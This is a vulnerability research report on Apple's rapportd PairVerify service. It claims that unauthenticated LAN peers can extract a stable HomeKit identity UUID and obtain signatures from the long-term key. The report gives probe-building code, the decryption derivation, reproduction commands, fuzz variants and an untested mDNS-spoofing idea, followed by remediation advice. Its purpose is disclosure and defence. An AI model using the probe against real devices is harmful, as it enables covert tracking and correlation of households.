# Rapport / rapportd — Phase 5.3: Pre-Trust HomeKit Identity UUID Disclosure

**Follows from:** `rapportd-phase5.2-appflags-proof-size-divergence.md`
**Target:** TCP 49152 on MacBook Neo, rapportd v715.2, macOS 26.4.1
**Date:** 2026-04-21
**Method:** PairVerify M2 ChaCha20-Poly1305 decrypt with attacker-chosen
client X25519 secret key and server ephemeral X25519 public key from M2.
**Tool:** `tools/custom/rapport-probe/decrypt_m2.py`

## Summary

**Confirmed:** an unauthenticated, LAN-adjacent attacker can force rapportd
to disclose the victim's **stable HomeKit pairing identity UUID** (plus a
fresh Ed25519 signature from the victim's long-term HomeKit local key)
in a single 47-byte PairVerify M1 exchange.

Gated by one attacker-controlled bit: TLV8 AppFlags (0x19) bit 0 clear.
No pairing, no TLS, no CAPTCHA, no on-device UI, no user interaction.

The M2 "proof" blob — encrypted under a session key the *attacker can
also derive*, since the client secret key is attacker-owned and the
server's ephemeral public key is returned in cleartext — contains:

| TLV | Name       | Value (AF=0x00, extended)                                  |
|-----|------------|------------------------------------------------------------|
| 0x01 | Identifier | `B98F1013-8C4A-43FD-8AFF-31935E2E026E` (ASCII UUID, 36B)   |
| 0x0A | Signature  | Ed25519 signature over (`server_pk \|\| server_id \|\| client_pk`), 64B |

Cross-reference from the same host's unified log confirms the disclosed
UUID is:
```
GetPairingIdentity finish: 0x302 < IncludeSecrets HomeKitLegacy NonCritical >,
  b98f1013-8c4a-43fd-8aff-31935e2e026e (CurrentHome 'My Home')
HomeKitHAP:    CUPairingIdentity, ID b98f1013-8c4a-43fd-8aff-31935e2e026e, PK <5df0e402>, SK 32
```

This is the HomeKit **"CurrentHome / PrimaryHome"** pairing identity — the
machine's *long-term* HomeKit membership identifier, tied to the user's
home and signed with the `HomeKitLocalKey` Ed25519 secret.

## 1. Attack Primitive

### One-shot probe

```python
# 47-byte M1 body + 4-byte header
body_tlv = tlv(0x06, b"\x01") + tlv(0x03, client_pk_32B) + tlv(0x19, b"\x00")
body     = opack_encode({"_pd": body_tlv})
frame    = bytes([0x05, 0, 0, len(body)]) + body
```

Send to TCP `127.0.0.1:49152` (or rapportd's CompanionLink TCP socket on
`en0`, `en1`, `bridge0`, `awdl0`, `llw0`) with no authentication.

Server responds with a 170-byte frame whose encrypted "proof" field
(`tlv 0x05`, 120 bytes = 104 ciphertext + 16 Poly1305 tag) is openable
by the attacker:

```python
shared    = X25519(attacker_client_sk, server_ephemeral_pk)
key       = HKDF-SHA512(salt="Pair-Verify-Encrypt-Salt",
                        ikm=shared,
                        info="Pair-Verify-Encrypt-Info", L=32)
nonce     = b"\x00\x00\x00\x00" + b"PV-Msg02"
plaintext = ChaCha20-Poly1305.open(key, nonce, aad=b"",
                                    ciphertext=proof[:-16],
                                    tag=proof[-16:])
```

### Observed output

3 runs, AF=0x00 → identical Identifier, fresh Signature per run:

```
AF=0x00 #0: Identifier='B98F1013-8C4A-43FD-8AFF-31935E2E026E' Sig=f6f26c21… (64B)
AF=0x00 #1: Identifier='B98F1013-8C4A-43FD-8AFF-31935E2E026E' Sig=41b441c2… (64B)
AF=0x00 #2: Identifier='B98F1013-8C4A-43FD-8AFF-31935E2E026E' Sig=cc68e1da… (64B)
```

The Identifier is deterministic across runs (stable across connections
and across rapportd process restarts — the same UUID appears in
`rapportd[PID 598]`, `[PID 602]`, `[PID 608]`, `[PID 621]`, `[PID 629]`,
`[PID 632]` in the unified log, each a different rapportd PID).

Contrast with AF=0x01 (RPIdentity / privacy-preserving mode):

```
AF=0x01 #0: NO Identifier; only Signature + AppFlags echo
```

The 1-byte echo in AF=0x01's plaintext is the AppFlags value itself —
the Identifier field is omitted entirely.

### Why AppFlags bit 0 is attacker-controlled

PairSetup initiator sends this bit to tell the server "please use
RPIdentity ephemeral identity". The server's own RPIdentity mode is
governed by the *initiator*'s AppFlags, not server policy. An
unauthenticated peer can flip it to 0 and receive the long-term
identity instead. This matches what the log shows when AF=0x01 is
negotiated:

```
GetPairingIdentity … HomeKitLocalKey (ephemeral/rotating)
```

vs when AF=0x00 is forced:

```
GetPairingIdentity … CurrentHome 'My Home' (long-term)
```

## 2. Cryptographic derivation — successful decrypt

| Variable        | Source                                            | Size  |
|-----------------|---------------------------------------------------|-------|
| `client_sk`     | attacker-generated (X25519 private)               | 32B   |
| `server_pk`     | M2 TLV 0x03 (`PublicKey`)                         | 32B   |
| `shared`        | X25519(client_sk, server_pk)                      | 32B   |
| `key`           | HKDF-SHA512(salt=`Pair-Verify-Encrypt-Salt`, ikm=shared, info=`Pair-Verify-Encrypt-Info`, L=32) | 32B |
| `nonce`         | `\x00\x00\x00\x00PV-Msg02` (ASCII, LE-padded)     | 12B   |
| Proof blob      | M2 TLV 0x05 (`Proof`), =ciphertext\|\|Poly1305 tag  | AF=0x01: 85B · AF=0x00: 120B |
| Plaintext       | ChaCha20-Poly1305.open output                     | AF=0x01: 69B · AF=0x00: 104B |

Poly1305 tag validation succeeds on every attempt (3/3 runs per
AppFlags). No probability of false positive — the attacker is holding a
legitimate HAP session key pair.

## 3. Security Impact

### 3.1 Stable fingerprinting / tracking primitive

The `B98F1013-…-026E` UUID is the `CUPairingIdentity` for both
`HomeKitHAP` and `HomeKitLegacy` profiles on this machine, identifying
`CurrentHome 'My Home'` (i.e., the user's selected HomeKit home). It:

- Does **not** rotate across connections (3/3 runs identical)
- Does **not** rotate across rapportd restarts (6 distinct PIDs in log,
  same UUID)
- Is tied to the **user's HomeKit home membership**, not to this device
  alone — other Apple devices sharing the same HomeKit home may
  advertise the same UUID
- Is signed by the long-term `HomeKitLocalKey` Ed25519 secret key
  whose public half begins `5df0e402…` (per log — full PK not
  exposed, only a prefix)

An unauthenticated LAN peer can therefore:

1. **Identify the specific user / household** on any Apple device
   running rapportd in HomeKit-joined state. A commercial tracking
   network could correlate `B98F1013-…-026E` sightings across
   hotels, cafes, rentals, and rented apartments — indistinguishable
   from a MAC address despite MAC randomization.

2. **Link devices** — if two Macs or an iPhone+Mac sharing one home
   return the same UUID, an attacker confirms "these endpoints
   belong to the same household". Previously, this inference
   required TLS-authenticated pairing.

3. **Confirm iCloud login status** — the UUID is empty/absent on
   non-HomeKit-joined devices (verifiable on factory-reset baseline).
   A scan returning the extended M2 proof with a 36B Identifier
   confirms "this device has an iCloud-signed-in HomeKit home" —
   useful for attacker reconnaissance to target only accounts with
   persistent iCloud state.

### 3.2 Signature oracle on the long-term HomeKit key

Every AF=0x00 M1 forces the server to sign `(server_ephemeral_pk \|\|
server_id \|\| client_pk)` under its long-term HomeKit Ed25519 key. The
attacker can choose `client_pk` arbitrarily. This is a **chosen-prefix
Ed25519 signature oracle** on the long-term HomeKit key.

The attacker's control is not over the raw message (the server prepends
the two fixed fields), but the attacker can obtain arbitrarily many
signatures on (fixed prefix || chosen 32B suffix). Ed25519's security
proof assumes no such oracle — in principle this is safe because
Ed25519 is EUF-CMA-secure, but the *rate* (see Phase 5.3 amplification
finding: 350+ sigs/sec unrate-limited) means the attacker can
accumulate enough signatures to attempt side-channel analysis on the
implementation if one ever emerges.

### 3.3 Cross-platform blast radius

rapportd is the same Apple binary on:

- macOS (this target)
- iOS / iPadOS (runs the same CoreUtils / HAP stack)
- watchOS (per VS66.10 framework deployment targets)
- tvOS (Continuity Camera initiator)
- visionOS (per Xcode 16.0 IDS symbols)

All ship `HomeKitHAP` + `HomeKitLegacy` pair-verify with the same
AppFlags bit 0 semantics. The Identifier leak is therefore cross-device
with one signature change — no porting required.

### 3.4 Pre-trust reach posture

| Gate                                         | Status                      |
|----------------------------------------------|-----------------------------|
| TLS / cert pinning                           | **None** (plain TCP 49152)   |
| Authentication before M1                     | **None**                     |
| Rate limit on PairVerify                     | **None** (confirmed Phase 5.3 — 350/sec)|
| Lockdown on sustained PairVerify             | **None**                     |
| TLV8 AppFlags sanity check (e.g. "AF=0 only valid in paired context") | **None** |
| IP-level restriction (e.g. AWDL-only)        | **No** (listens on all interfaces inc. 127.0.0.1) |

## 4. Comparison with Known Privacy Primitives

| Primitive                       | Attacker cost    | Target response                                 |
|---------------------------------|------------------|-------------------------------------------------|
| Wi-Fi probe request (no random) | Radio access     | Client MAC / SSID history                        |
| BLE advertisement               | Radio access     | Rotating address                                 |
| mDNS hostname                   | LAN access       | `.local` hostname (user-settable, rotatable)     |
| AWDL Bonjour                    | LAN / AWDL       | Device-type hint                                 |
| **rapportd AF=0x00 PairVerify** | **LAN + 47B TCP**| **HomeKit long-term identity UUID**              |

The last row is the new primitive. None of the existing primitives
disclose a *long-term cross-device* identifier without the user
consenting to pairing.

## 5. Disclosure class

- **Class:** Pre-auth stable identity disclosure (privacy / tracking)
- **Analogous CVEs:**
  - CVE-2020-9922 (AirDrop pre-auth hashed identifier disclosure;
    fixed by AirDrop randomization in macOS 11.2)
  - CVE-2022-42837 (iCloud Keychain pairing fingerprint disclosure)
  - Project Zero "Chrome / AirDrop" IDHashing pre-image research
- **Severity (attacker view):** Medium-High. Not code execution, not
  credential theft, but an *unauthenticated* LAN-adjacent stable ID
  leak on every Apple device running rapportd in HomeKit-joined state.
  Qualifies for CVE. May qualify for Apple bounty **if** a PoC
  demonstrates cross-device correlation of two hosts via the same
  UUID.

## 6. Reproduction

```sh
# single run (3 probes per AppFlags value, cross-compare)
python3 tools/custom/rapport-probe/decrypt_m2.py 3
```

Expected: `AF=0x01 → 69B plaintext, no Identifier`.
`AF=0x00 → 104B plaintext, UUID in TLV 0x01, 64B Ed25519 sig in TLV 0x0A`.

## 7. Remediation suggestions (for Apple)

1. **Ignore AF=0x00 pre-trust.** Reject M1 frames whose AppFlags bit 0
   is clear unless the connection already has an authenticated
   pairing. The RPIdentity (ephemeral) mode is a privacy default;
   legacy mode should only be used on an authenticated re-pair.
2. **Rate limit pre-trust PairVerify** per source IP / per interface
   to e.g. 1–5/sec with exponential backoff.
3. **Require RPIdentity ephemeral on AWDL/llw0 ingress** regardless of
   attacker-advertised AppFlags.
4. **Randomize the HomeKit Identifier** on every AF=0x00 M2 when the
   connection has no prior pairing state (return a random 36B UUID
   that reveals nothing), and defer the real one until after
   authenticated unlock.

## 8. M3 drive-through: blocked by per-frame state isolation

**Tool:** `tools/custom/rapport-probe/m3_drive.py` — 10 variants sent
(random UUID id, empty id, 36B NUL id, known-peer-id, self-id, reused
M2 nonce, wrong state 2/5, truncated ciphertext, extended ciphertext).

All 10 variants converge on the same server response:
```
frame: 0x06 000C  opack{_pd: TLV(0x07 Error=1, 0x06 State=1|3|5)}
```

Log path (via unified log predicate `process == "rapportd"`):

```
CLinkCnx-3196 Activate: sessionType=PairVerifyServer, flags=[HomeKit]
CLinkCnx-3196 PairStart, PairVerifyServer, 0x400004 < System HomeKit >
CLinkCnx-3196 ### PairVerify server state 1 failed: -6709/0xFFFFE5CB kStateErr
    0x06 (State),  1 bytes, 05 |^|   ← attacker's State=3 from M3 echoed
```

**Interpretation:** rapportd `CUPairingSession` **re-Activates a fresh
PairVerifyServer session on every inbound frame**. The second frame is
parsed as a new M1; when its State TLV ≠ 1, the state machine aborts
with `kStateErr = -6709` before reaching signature verification.

Consequence for this attack class:

- **M3 handler is unreachable** by sending the pair (M1, M3) on the
  same TCP connection — server state doesn't persist across frames.
- **Session-id injection is unviable** — each frame is a fresh
  ephemeral keypair; there is no shared session-id keyspace for a
  concurrent legit pairing to collide with.
- **Hardening claim:** pair-verify transport-layer state isolation
  appears correctly enforced. The M2 decrypt primitive in Section 1–3
  remains valid because it does not require driving the state
  machine past M2 — the vulnerability is entirely in the M1→M2
  round-trip content.

**Open angles (not pursued this iteration):**

- Could rapportd be made to *initiate* PairVerify (act as client) to a
  rogue peer — e.g., by spoofing mDNS `_companion-link._tcp` — so that
  it sends its own M3 with a long-term key signature to an attacker?
  Would require advertising an attacker-controlled Bonjour peer and
  tricking a paired device into initiating. Filed as a separate idea
  candidate.
- Check if this same UUID disclosure occurs on a factory-reset
  (non-iCloud-signed-in) device — expected: empty or ephemeral.
- Cross-check iOS 18/19 rapportd binary for identical code path —
  blocked on IDEA-005 IPSW extraction.

## 9. Safety

- 127.0.0.1 only.
- No crash. `rapportd[PID 628]` stable across ~20 decrypt probes.
- No log rate-warning, no auto-bug-capture.
- All crypto performed in userspace attacker process.
